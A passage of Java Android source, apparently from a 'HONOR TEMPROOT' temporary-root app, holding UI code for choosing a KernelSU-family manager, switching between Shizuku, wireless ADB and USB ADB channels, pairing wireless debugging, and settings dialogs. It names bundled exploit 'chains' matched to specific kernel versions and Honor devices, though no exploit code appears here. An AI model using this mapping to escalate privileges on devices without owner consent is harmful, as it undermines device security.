            final int idx = i;
            ManagerInfo m = managers.get(i);
            String[] bb = bundledManagerInfo(m.pkg);
            int bcode = 0;
            try { bcode = Integer.parseInt(bb[0]); } catch (Throwable ignored) {}
            String subtitle = m.pkg + " · "
                    + (m.installed ? m.version : tr("未安装", "not installed"))
                    + (m.installed && bcode > m.versionCode
                            ? tr(" · 内置 " + bb[1] + " 可更新", " · bundled " + bb[1] + " available")
                            : "");
            addSelectorRow(rows, i == selectedManager, m.name, subtitle,
                    C_TEXT, null, C_MUTED, "",
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            if (holder[0] != null) holder[0].dismiss();
                            selectManager(idx);
                        }
                    });
        }
        Button upd = makeButton(tr("管理器更新 / 已安装版本同步", "Manager update & sync"),
                C_BTN, C_TEXT);
        upd.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) {
                    try { holder[0].dismiss(); } catch (Throwable ignored) {}
                }
                showManagerUpdateDialog();
            }
        });
        rows.addView(upd, dialogButtonParams());
        showChoiceDialog("MANAGER", tr("选择 root 管理器", "Choose root manager"),
                tr("当前管理器", "Current manager"), rows,
                tr("取消", "Cancel"), holder, null);
    }

    private void selectManager(int idx) {
        if (idx < 0 || idx >= managers.size()) return;
        ManagerInfo m = managers.get(idx);
        if (honeyLabelForKernel(currentKernel()) != null
                && CHAIN_99491.equals(selectedChain)
                && !SUKISU_NOVA_PKG.equals(m.pkg)) {
            append("[!] 当前 HOneClick 125 内核需要 SukiSU Nova 管理器\n");
            Toast.makeText(this,
                    "当前 125 载荷绑定 SukiSU Nova，不能使用 " + m.name,
                    Toast.LENGTH_LONG).show();
            return;
        }
        selectedManager = idx;
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putString("manager", m.pkg).apply();
        refreshManagerRows();
        append("[*] 已选择管理器: " + m.name + " (" + m.pkg + ")\n");
    }

    private void activateSelectedManager() {
        if (selectedManager >= 0 && selectedManager < managers.size()) {
            ManagerInfo m = managers.get(selectedManager);
            if (m.installed) openManager(m.pkg);
            else installManager(m);
        } else {
            showManagerChooser();
        }
    }

    private void refreshChannelRows() {
        if (channelList == null) return;
        channelList.removeAllViews();
        final String[] names = {
                "Shizuku",
                tr("无线调试（免 Shizuku）", "Wireless debugging (no Shizuku)"),
                tr("USB 调试（电脑命令）", "USB debugging (PC command)")
        };
        final int[] modes = {Shell.MODE_SHIZUKU, Shell.MODE_ADB, Shell.MODE_USB};
        String currentName = names[0];
        for (int i = 0; i < modes.length; i++) {
            if (modes[i] == Shell.getMode()) {
                currentName = names[i];
                break;
            }
        }
        addSelectorRow(channelList, false, currentName,
                tr("运行模式 · 点击切换", "Execution mode · tap to change"),
                C_ACCENT, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        showChannelModeDialog();
                    }
                });
        updateChannelButtons();
    }

    private void showChannelModeDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        final String[] names = {
                "Shizuku",
                tr("无线调试（免 Shizuku）", "Wireless debugging (no Shizuku)"),
                tr("USB 调试（电脑命令）", "USB debugging (PC command)")
        };
        final String[] subtitles = {
                tr("检查并授权 Shizuku", "Check and authorize Shizuku"),
                tr("配对并连接无线调试，不依赖 Shizuku",
                        "Pair and connect wireless debugging without Shizuku"),
                tr("复制电脑端命令，由 USB ADB 执行",
                        "Copy a PC command for USB ADB execution")
        };
        final int[] modes = {Shell.MODE_SHIZUKU, Shell.MODE_ADB, Shell.MODE_USB};
        for (int i = 0; i < modes.length; i++) {
            final int mode = modes[i];
            addSelectorRow(content, Shell.getMode() == mode, names[i], subtitles[i],
                    C_TEXT, null, C_MUTED, "",
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            if (holder[0] != null) holder[0].dismiss();
                            applyChannelMode(mode);
                        }
                    });
        }
        showChoiceDialog("MODE", tr("运行模式", "Execution mode"),
                tr("选择执行通道", "Choose an execution channel"),
                content, tr("取消", "Cancel"), holder, null);
    }

    private void applyChannelMode(final int mode) {
        if (runBtn != null && !runBtn.isEnabled()) return;
        String name;
        if (mode == Shell.MODE_ADB) {
            name = tr("无线调试（免 Shizuku）", "Wireless debugging (no Shizuku)");
        } else if (mode == Shell.MODE_USB) {
            name = tr("USB 调试（电脑命令）", "USB debugging (PC command)");
        } else {
            name = "Shizuku";
        }
        if (mode != Shell.MODE_ADB) {
            stopPairDiscovery();
            stopConnectDiscovery();
            PairNotifier.cancelPairing(MainActivity.this);
        }
        Shell.setMode(mode);
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putInt("channel", mode).apply();
        refreshChannelRows();
        append("[*] 运行模式: " + name + "\n");
        if (mode == Shell.MODE_ADB) {
            if (LocalAdb.isConnected()) {
                setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            } else {
                setStatus("状态：无线调试未连接，请先配对/连接", "#D8B36C");
            }
        } else if (mode == Shell.MODE_USB) {
            setStatus("状态：USB 调试：复制电脑命令并在电脑终端运行", "#D8B36C");
        } else {
            setStatus("状态：已切换到 Shizuku 通道，点击检查并授权", "#D8B36C");
        }
    }

    private void updateChannelButtons() {
        if (checkBtn == null || permBtn == null) return;
        if (Shell.isAdb()) {
            permBtn.setVisibility(View.GONE);
            checkBtn.setText(tr("开启配对", "Start pairing"));
            if (runBtn != null) runBtn.setText(tr("开始提权", "Start root"));
        } else if (Shell.isUsb()) {
            permBtn.setVisibility(View.VISIBLE);
            checkBtn.setText(tr("USB 调试说明", "USB debugging help"));
            permBtn.setText(tr("复制 Windows 命令", "Copy Windows command"));
            if (runBtn != null) runBtn.setText(tr("复制 Linux/macOS 命令", "Copy Linux/macOS command"));
        } else {
            permBtn.setVisibility(View.GONE);
            checkBtn.setText(tr("Shizuku 检查并授权", "Check and authorize Shizuku"));
            if (runBtn != null) runBtn.setText(tr("开始提权", "Start root"));
        }
        if (runBtn != null) {
            if (preferredChainForKernel(targetKernelRelease) == null) {
                runBtn.setText(tr("该版本无内置载荷", "No bundled payload for this version"));
            } else if (!targetKernelRelease.equals(currentKernel())) {
                runBtn.setText(tr("所选内核与当前不一致", "Selected kernel mismatch"));
            }
        }
    }

    private EditText addDialogField(LinearLayout box, String label, String value,
                                    String hint, int inputType) {
        TextView tv = new TextView(this);
        tv.setText(label);
        tv.setTextColor(C_MUTED);
        tv.setTextSize(10);
        tv.setLetterSpacing(0.04f);
        tv.setPadding(0, dp(10), 0, dp(4));
        box.addView(tv);
        EditText et = new EditText(this);
        et.setText(value);
        et.setHint(hint);
        et.setInputType(inputType);
        et.setSingleLine(true);
        et.setTextColor(C_TEXT);
        et.setHintTextColor(C_MUTED);
        et.setTextSize(13);
        et.setBackground(rounded(C_ROW, C_STROKE, 14));
        et.setPadding(dp(12), dp(10), dp(12), dp(10));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        box.addView(et, lp);
        return et;
    }

    private void addFormButtons(LinearLayout parent, final Dialog[] holder,
                                String confirmLabel, final Runnable onConfirm) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        Button cancel = makeButton(tr("取消", "Cancel"), C_BTN, C_TEXT);
        Button confirm = makeButton(confirmLabel, C_ACCENT, C_ACCENT_FG);
        cancel.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });
        confirm.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (onConfirm != null) onConfirm.run();
            }
        });
        LinearLayout.LayoutParams lp1 = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp1.rightMargin = dp(4);
        row.addView(cancel, lp1);
        LinearLayout.LayoutParams lp2 = new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        lp2.leftMargin = dp(8);
        row.addView(confirm, lp2);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(14);
        parent.addView(row, lp);
    }

    private void showMessageCard(String kicker, String title, String message) {
        showMessageCard(kicker, title, message, C_WARN);
    }

    private void showMessageCard(String kicker, String title, String message, int color) {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, message, color);
        showCardDialog(kicker, title, "", content, "", tr("关闭", "Close"),
                holder, null, 0.55f);
    }

    private void showPairDialog() {
        final SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "两种方式：① 输入 6 位配对码：IP 和端口填系统「使用配对码配对设备」弹窗里的信息；"
                        + "② 配对码留空：表示已经保存过配对记录，直接连接，此时端口填无线调试主页显示的【连接端口】。\n"
                        + "配对成功后会自动查找连接端口；手动已配对模式会直接使用你填写的连接端口。",
                "Two ways: ① enter the 6-digit code and the IP/pairing port from the system pairing dialog; "
                        + "② leave the code empty if already paired and enter the connection port shown on the "
                        + "Wireless debugging page. Pairing finds the connection port automatically; "
                        + "the already-paired mode connects with the port you enter."),
                C_MUTED);
        Button autoWd = makeButton(tr(
                "自动关开无线调试，显示 IP / 端口",
                "Cycle wireless debugging to show IP / port"), C_BTN, C_TEXT);
        autoWd.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
                startPairedReconnect(true);
            }
        });
        LinearLayout.LayoutParams autoWdLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        autoWdLp.bottomMargin = dp(6);
        content.addView(autoWd, autoWdLp);
        String savedHost = sp.getString("adb_host", "");
        if (savedHost.isEmpty()) {
            String ip = currentWifiIPv4();
            if (ip != null && !ip.isEmpty()) savedHost = ip;
        }
        if (savedHost.isEmpty()) savedHost = "127.0.0.1";
        String savedConn = sp.getString("adb_connect_port", "");
        String savedPair = sp.getString("adb_pair_port", "");
        String portDefault = !savedConn.isEmpty() ? savedConn : savedPair;
        final EditText host = addDialogField(content,
                tr("IP 地址 / 主机", "IP address / host"),
                savedHost,
                "例如 192.168.1.20 或 127.0.0.1",
                InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_URI);
        final EditText port = addDialogField(content,
                tr("端口（配对端口 / 连接端口）", "Port (pairing / connection)"),
                portDefault, "有配对码填配对端口；留空配对码填连接端口",
                InputType.TYPE_CLASS_NUMBER);
        final EditText code = addDialogField(content,
                tr("6 位配对码（可留空）", "6-digit code (optional)"), "",
                "已配对可留空，直接连接", InputType.TYPE_CLASS_NUMBER);
        addFormButtons(content, holder, tr("配对 / 连接", "Pair / Connect"), new Runnable() {
            public void run() {
                submitPairInputs(holder, host, port, code, sp);
            }
        });
        showCardDialog("WIRELESS", tr("配对无线调试", "Pair wireless debugging"),
                tr("已配对可留空配对码直接连接", "Leave the code empty if already paired"),
                content, "", null, holder, null, 0.78f);
    }

    private void submitPairInputs(final Dialog[] holder, final EditText host,
                                  final EditText port, final EditText code,
                                  final SharedPreferences sp) {
        final String hIn = host.getText().toString().trim();
        final String psIn = port.getText().toString().trim();
        final String c = code.getText().toString().trim();
        final boolean connectOnly = c.isEmpty();
        String hTarget = hIn;
        String psTarget = psIn;
        if (connectOnly) {
            // Already paired: allow using the saved host/connection port.
            if (hTarget.isEmpty()) hTarget = sp.getString("adb_host", "");
            if (psTarget.isEmpty()) psTarget = sp.getString("adb_connect_port", "");
        }
        if (hTarget.isEmpty()) {
            showMessageCard("WIRELESS", tr("输入不完整", "Incomplete input"),
                    tr("请输入 IP 地址或主机名；已配对模式也可使用之前保存的 IP。",
                            "Enter the IP address or host; the saved IP can be used when already paired."));
            return;
        }
        int psVal = -1;
        try { psVal = Integer.parseInt(psTarget); } catch (Throwable ignored) {}
        if (psVal <= 0 || psVal > 65535) {
            showMessageCard("WIRELESS", tr("输入不完整", "Incomplete input"),
                    tr("请输入端口：有配对码时填配对弹窗的配对端口；配对码留空时填无线调试主页的连接端口。",
                            "Enter the pairing port with a code, or the connection port when the code is empty."));
            return;
        }
        if (!connectOnly && (c.length() != 6 || !c.matches("\\d{6}"))) {
            showMessageCard("WIRELESS", tr("配对码格式不对", "Invalid pairing code"),
                    tr("配对码必须是 6 位数字；不输入则按“已配对”直接连接（此时端口填连接端口）。",
                            "The code must be 6 digits; leave it empty to connect as already paired "
                                    + "(enter the connection port)."));
            return;
        }
        if (holder[0] != null) holder[0].dismiss();
        final String hFinal = hTarget;
        final String psFinal = psTarget;
        if (connectOnly) {
            sp.edit().putString("adb_host", hFinal)
                    .putString("adb_connect_port", psFinal)
                    .putBoolean("pair_prompt_pending", false).apply();
            setStatus("状态：正在连接无线调试（已配对，无需配对码）…", "#D8B36C");
            append("[*] 已配对模式：不输入配对码，直接连接 " + hFinal + ":" + psFinal + "…\n");
        } else {
            sp.edit().putString("adb_host", hFinal).putString("adb_pair_port", psFinal)
                    .putBoolean("pair_prompt_pending", false).apply();
            setStatus("状态：正在配对无线调试…", "#D8B36C");
            append("[*] 正在配对无线调试…\n");
        }
        new Thread(new Runnable() {
            public void run() {
                boolean ok = false;
                String err = "";
                try {
                    LocalAdb.init(MainActivity.this);
                    int p2 = -1;
                    try { p2 = Integer.parseInt(psFinal); } catch (Throwable ignored) {}
                    if (hFinal.isEmpty() || p2 <= 0 || p2 > 65535) {
                        err = "信息不完整；请重新填写 IP 和端口";
                    } else if (connectOnly) {
                        append("[*] 正在连接无线调试 " + hFinal + ":" + p2
                                + "（已配对，无需配对码）…\n");
                        for (int attempt = 0; attempt < 3 && !ok; attempt++) {
                            try {
                                ok = LocalAdb.connect(hFinal, p2);
                                if (!ok) err = "ADB 未接受连接（IP/连接端口可能已变化，或配对记录已失效）";
                            } catch (Throwable t) {
                                err = t.toString();
                            }
                            if (!ok && attempt < 2) Thread.sleep(1200L);
                        }
                    } else {
                        append("[*] 正在配对无线调试 " + hFinal + ":" + p2 + "…\n");
                        for (int attempt = 0; attempt < 3 && !ok; attempt++) {
                            try {
                                ok = LocalAdb.pair(hFinal, p2, c);
                                if (!ok) err = "ADB 未接受配对（配对码或端口可能已失效）";
                            } catch (Throwable t) {
                                err = t instanceof java.net.ConnectException
                                        ? "配对端口已失效或被关闭；请重新打开系统配对码页面"
                                        : t.toString();
                            }
                            if (!ok && attempt < 2) Thread.sleep(1500L);
                        }
                    }
                } catch (Throwable t) {
                    err = t.toString();
                }
                final String fErr = err;
                if (ok) {
                    sp.edit().putBoolean("pair_result_ok", true)
                            .putString("pair_result_error", "")
                            .putLong("pair_last_success_time",
                                    System.currentTimeMillis())
                            .putLong("pair_result_time",
                                    System.currentTimeMillis())
                            .putBoolean("connect_port_auto_armed", false).apply();
                    if (connectOnly) {
                        sp.edit().putString("adb_connect_port", psFinal).apply();
                        append("[+] 已配对模式：无线调试已连接（无需配对码）\n");
                        setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
                    } else {
                        append("[*] 无线调试配对成功，正在自动查找连接端口…\n");
                        setStatus("状态：配对成功，正在自动查找连接端口…", "#D8B36C");
                        ui.post(new Runnable() {
                            public void run() {
                                maybeAutoConnectAfterPair();
                            }
                        });
                    }
                } else if (connectOnly) {
                    append("[-] 已配对连接失败: " + fErr + "\n");
                    append("[-] 请确认：无线调试已配对本机，且端口填的是无线调试主页的【连接端口】，"
                            + "不是配对弹窗里的配对端口；必要时先用配对码配对一次。\n");
                    setStatus("状态：已配对连接失败，请检查连接端口", "#D88F8F");
                } else {
                    long lastSuccess = sp.getLong("pair_last_success_time", 0);
                    long now2 = System.currentTimeMillis();
                    if (lastSuccess > 0 && now2 - lastSuccess < 10 * 60 * 1000L) {
                        append("[*] 忽略手动配对失败（本次开机已配对成功，无需重复配对）\n");
                    } else {
                        sp.edit().putBoolean("pair_result_ok", false)
                                .putString("pair_result_error", fErr)
                                .putLong("pair_result_time", now2).apply();
                        append("[-] 无线调试配对失败: " + fErr + "\n");
                        setStatus("状态：配对失败，请重试", "#D88F8F");
                    }
                }
            }
        }).start();
    }

    private String pcManagerToken() {
        if (selectedManager >= 0 && selectedManager < managers.size()) {
            String pkg = managers.get(selectedManager).pkg;
            if (KERNELSU_PKG.equals(pkg)) return "kernelsu";
            if ("com.rifsxd.ksunext".equals(pkg)) return "ksunext";
            if ("com.sukisu.ultra".equals(pkg)) return "sukisu";
            if ("com.sukisu.nova".equals(pkg)) return "nova";
        }
        return "kernelsu";
    }

    private String pcChainToken() {
        if (CHAIN_98260.equals(selectedChain)) return "98260";
        if (CHAIN_53361.equals(selectedChain)) return "53361";
        if (CHAIN_143204.equals(selectedChain)) return "143204";
        if (CHAIN_43499.equals(selectedChain)) return "43499";
        return "99491";
    }

    private static String supportedKernelVersionsForChain(String chain) {
        if (CHAIN_143204.equals(chain)) return "6.12.81 / 6.12.58 (g142)";
        if (CHAIN_43499.equals(chain)) return "5.10.236 (荣耀 90 / REA-NX9)";
        if (CHAIN_98260.equals(chain)) return "6.12.58 / 6.12.38";
        return "6.12.58";
    }

    private String appVersionLabel() {
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            return "v" + pi.versionName + "（" + pi.getLongVersionCode() + "）";
        } catch (Throwable t) {
            return "未知";
        }
    }

    private String appUpdateDate() {
        try {
            PackageInfo pi = getPackageManager().getPackageInfo(getPackageName(), 0);
            return new SimpleDateFormat("yyyy-MM-dd", Locale.getDefault())
                    .format(new Date(pi.lastUpdateTime));
        } catch (Throwable t) {
            return "未知";
        }
    }

    private void showSettingsDialog() {
        final Dialog[] holder = new Dialog[1];
        Dialog dialog = new Dialog(this);
        dialog.requestWindowFeature(Window.FEATURE_NO_TITLE);
        dialog.setCancelable(true);
        dialog.setCanceledOnTouchOutside(true);

        FrameLayout overlay = new FrameLayout(this);
        overlay.setBackgroundColor(Color.parseColor("#B8000000"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(cardBackground());
        card.setPadding(0, dp(18), 0, 0);
        card.setClickable(true);
        card.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {}
        });

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);
        int hp = dp(20);
        header.setPadding(hp, 0, dp(14), dp(8));

        LinearLayout titleCol = new LinearLayout(this);
        titleCol.setOrientation(LinearLayout.VERTICAL);
        titleCol.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView kicker = new TextView(this);
        kicker.setText("HONOR TEMPROOT");
        kicker.setTextColor(C_ACCENT);
        kicker.setTextSize(9);
        kicker.setLetterSpacing(0.14f);
        kicker.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        titleCol.addView(kicker);
        TextView title = new TextView(this);
        title.setText(tr("设置", "Settings"));
        title.setTextColor(C_TEXT);
        title.setTextSize(26);
        title.setTypeface(Typeface.create("sans-serif-light", Typeface.NORMAL));
        title.setPadding(0, dp(2), 0, 0);
        titleCol.addView(title);
        header.addView(titleCol);

        final Button close = makeIconButton("×");
        close.setTextSize(22);
        close.setContentDescription(tr("关闭", "Close"));
        close.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });
        header.addView(close, new LinearLayout.LayoutParams(dp(38), dp(38)));
        card.addView(header);

        ScrollView sc = new ScrollView(this);
        sc.setVerticalScrollBarEnabled(false);
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int cp = dp(16);
        content.setPadding(cp, dp(4), cp, dp(12));
        sc.addView(content);

        addSettingsSection(content, tr("外观", "GENERAL"));
        addSettingsRow(content, tr("语言", "Language"),
                tr("切换界面语言", "Switch the interface language"),
                englishUi ? "English" : "简体中文",
                new View.OnClickListener() {
                    public void onClick(View v) { showLanguageDialog(); }
                });
        addSettingsRow(content, tr("主题", "Theme"),
                tr("深色 / 浅色", "Dark / Light"),
                lightTheme ? tr("浅色", "Light") : tr("深色", "Dark"),
                new View.OnClickListener() {
                    public void onClick(View v) { showThemeDialog(); }
                });

        addSettingsSection(content, tr("工具", "TOOLS"));
        addSettingsRow(content, tr("运行软件下载", "Runtime tools download"),
                tr("Shizuku、Shizuku-Next 与 KernelSU 系管理器",
                        "Shizuku, Shizuku-Next, and KernelSU-family managers"),
                null,
                new View.OnClickListener() {
                    public void onClick(View v) { showRuntimeDownloadsDialog(); }
                });
        settingsLogPath = addSettingsRow(content, tr("日志保存位置", "Log save location"),
                logPathSummary(), tr("更改", "Change"),
                new View.OnClickListener() {
                    public void onClick(View v) { showLogLocationDialog(); }
                });
        addSettingsRow(content, tr("发送日志", "Share logs"),
                tr("分享当前运行日志文本", "Share the current log text"),
                null,
                new View.OnClickListener() {
                    public void onClick(View v) { shareLogs(); }
                });
        addSettingsRow(content, tr("清除缓存", "Clear cache"),
                tr("清理缓存与已解压载荷，保留日志",
                        "Clear cache and extracted payloads; keep logs"),
                null,
                new View.OnClickListener() {
                    public void onClick(View v) { confirmClearCache(); }
                });

        addSettingsSection(content, tr("关于", "ABOUT"));
        addSettingsRow(content, tr("关于本软件", "About this app"),
                tr("检查更新 / 项目主页 / 下载源", "Updates, project home and download source"),
                appVersionLabel(),
                new View.OnClickListener() {
                    public void onClick(View v) { showAboutDialog(); }
                });

        card.addView(sc, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        View footerLine = new View(this);
        footerLine.setBackgroundColor(C_STROKE);
        card.addView(footerLine, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(1)));
        LinearLayout footer = new LinearLayout(this);
        footer.setGravity(Gravity.CENTER_VERTICAL);
        footer.setPadding(hp, dp(10), dp(18), dp(10));
        TextView footerHint = new TextView(this);
        footerHint.setText(tr("仅本次开机有效", "Valid for this boot only"));
        footerHint.setTextColor(C_MUTED);
        footerHint.setTextSize(10);
        footer.addView(footerHint, new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView footerClose = new TextView(this);
        footerClose.setText(tr("关闭", "Close"));
        footerClose.setTextColor(C_ACCENT);
        footerClose.setTextSize(12);
        footerClose.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        footerClose.setPadding(dp(12), dp(8), dp(4), dp(8));
        footerClose.setClickable(true);
        footerClose.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });
        footer.addView(footerClose);
        card.addView(footer);

        int screenW = getResources().getDisplayMetrics().widthPixels;
        int screenH = getResources().getDisplayMetrics().heightPixels;
        int cardW = screenW - dp(32);
        int cardH = (int) (screenH * 0.80f);
        overlay.addView(card, new FrameLayout.LayoutParams(cardW, cardH, Gravity.CENTER));
        overlay.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });

        dialog.setContentView(overlay);
        holder[0] = dialog;
        dialog.show();
        Window w = dialog.getWindow();
        if (w != null) {
            w.setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            w.setLayout(WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.MATCH_PARENT);
            w.clearFlags(WindowManager.LayoutParams.FLAG_DIM_BEHIND);
        }
    }

    private void addSettingsSection(LinearLayout parent, String label) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        View bar = new View(this);
        bar.setBackground(rounded(C_ACCENT, 0, 2));
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(dp(12), dp(2));
        blp.rightMargin = dp(8);
        row.addView(bar, blp);
        TextView text = new TextView(this);
        text.setText(label);
        text.setTextColor(C_MUTED);
        text.setTextSize(10);
        text.setLetterSpacing(0.1f);
        text.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        row.addView(text);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        lp.bottomMargin = dp(8);
        parent.addView(row, lp);
    }

    private TextView addSettingsRow(LinearLayout parent, String title, String subtitle,
                                    String trailing, View.OnClickListener click) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(settingsRowBackground());
        int p = dp(12);
        row.setPadding(p, p, dp(10), p);
        row.setClickable(true);
        row.setFocusable(true);

        View dot = new View(this);
        dot.setBackground(dotIndicator(C_ACCENT));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(6), dp(6));
        dlp.rightMargin = dp(11);
        row.addView(dot, dlp);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(C_TEXT);
        titleView.setTextSize(14);
        titleView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        col.addView(titleView);
        TextView subtitleView = new TextView(this);
        subtitleView.setText(subtitle);
        subtitleView.setTextColor(C_MUTED);
        subtitleView.setTextSize(10);
        subtitleView.setLineSpacing(0f, 1.15f);
        subtitleView.setPadding(0, dp(3), 0, 0);
        col.addView(subtitleView);
        row.addView(col);

        if (trailing != null && !trailing.isEmpty()) {
            TextView value = new TextView(this);
            value.setText(trailing);
            value.setTextColor(C_MUTED);
            value.setTextSize(11);
            value.setPadding(dp(8), 0, dp(4), 0);
            row.addView(value);
        }
        TextView arrow = new TextView(this);
        arrow.setText("›");
        arrow.setTextColor(C_MUTED);
        arrow.setTextSize(20);
        arrow.setPadding(0, 0, 0, 0);
        row.addView(arrow);

        row.setOnClickListener(click);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(6);
        parent.addView(row, lp);
        return subtitleView;
    }

    private Drawable settingsRowBackground() {
        StateListDrawable states = new StateListDrawable();
        states.addState(new int[]{android.R.attr.state_pressed},
                rounded(C_ROW_CURRENT, C_ACCENT_DIM, 16));
        states.addState(new int[0], rounded(C_ROW, 0, 16));
        return states;
    }

    private void addSettingsButton(LinearLayout box, String label, View.OnClickListener click) {
        Button b = makeButton(label, C_BTN, C_TEXT);
        box.addView(b, dialogButtonParams());
        b.setOnClickListener(click);
    }

    private void showLanguageDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addChoiceOptionRow(content, !englishUi, "简体中文",
                tr("中文界面", "Chinese interface"),
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putBoolean("ui_english", false).apply();
                        recreate();
                    }
                });
        addChoiceOptionRow(content, englishUi, "English",
                tr("英文界面", "English interface"),
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putBoolean("ui_english", true).apply();
                        recreate();
                    }
                });
        showChoiceDialog("LANGUAGE", tr("语言", "Language"),
                tr("切换界面语言", "Switch the interface language"),
                content, tr("取消", "Cancel"), holder, null);
    }

    private void showThemeDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addChoiceOptionRow(content, !lightTheme, tr("深色", "Dark"),
                tr("深色背景与薄荷绿强调色", "Dark background with mint accent"),
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putBoolean("ui_light", false).apply();
                        recreate();
                    }
                });
        addChoiceOptionRow(content, lightTheme, tr("浅色", "Light"),
                tr("浅色背景与墨绿强调色", "Light background with deep green accent"),
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                                .putBoolean("ui_light", true).apply();
                        recreate();
                    }
                });
        showChoiceDialog("APPEARANCE", tr("主题", "Theme"),
                tr("深色 / 浅色", "Dark / Light"),
                content, tr("取消", "Cancel"), holder, null);
    }

    private String logLocation() {
        return getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getString("log_location", "app");
    }

    private String currentLogLocationPath() {
        if ("download".equals(logLocation())) {
